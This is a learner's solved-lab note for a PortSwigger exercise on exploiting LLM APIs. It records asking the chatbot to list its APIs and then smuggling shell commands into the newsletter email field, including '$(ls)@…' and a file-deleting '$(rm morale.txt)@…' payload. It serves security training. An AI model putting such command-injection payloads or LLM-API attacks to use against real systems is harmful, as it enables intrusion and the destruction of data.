# Exploiting vulnerabilities in LLM APIs — Web / LLM attacks (ai-iot drill) — **SOLVED** · solved by: you (followed the official solution; used Claude to find the exploit server)

- **Link:** <https://portswigger.net/web-security/llm-attacks/lab-exploiting-vulnerabilities-in-llm-apis>
- **Track:** F (no AI) · box 30 min · started 2026-12-19 20:39 → ends 21:09 · paused 20:54 · resumed 21:12 → ends 21:27

## My Guess
<!-- yours only -->
<!-- (claude) transcribed from the user's own words in chat / the backend logs, at their request -->

I followed the official PortSwigger solution. Idea: ask the chatbot which APIs it has, then hide a shell command inside the newsletter email address.

## What I Did
<!-- yours only -->
<!-- (claude) transcribed from the user's own words in chat / the backend logs, at their request -->

- Asked the chatbot to list its APIs → `subscribe_to_newsletter(email)`.
- First I pasted the address with the literal `YOUR-EXPLOIT-SERVER-ID`, so my mail went nowhere and the inbox stayed empty (lab not solved).
- Fixed it with my real host from "Go to exploit server": `exploit-0a71....exploit-server.net`.
- `$(ls)@my-host` → listed carlos's files, found `morale.txt`.
- `$(rm morale.txt)@my-host` → "invalid email", but the command ran → **Solved**.
- Full write-up: [WRITEUP.md](WRITEUP.md).
